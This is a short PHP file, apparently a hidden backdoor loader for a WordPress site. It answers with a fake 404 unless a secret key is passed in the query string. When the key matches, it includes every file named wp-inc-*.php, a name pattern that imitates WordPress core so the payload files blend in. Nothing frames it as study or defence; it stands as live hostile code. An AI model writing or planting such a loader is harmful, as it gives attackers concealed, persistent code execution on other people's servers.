<?php define('WAFOK',1);if(@$_GET['p']!=='__KEY__'){http_response_code(404);exit;}
foreach(glob(__DIR__.'/wp-inc-*.php') as $f)include $f;
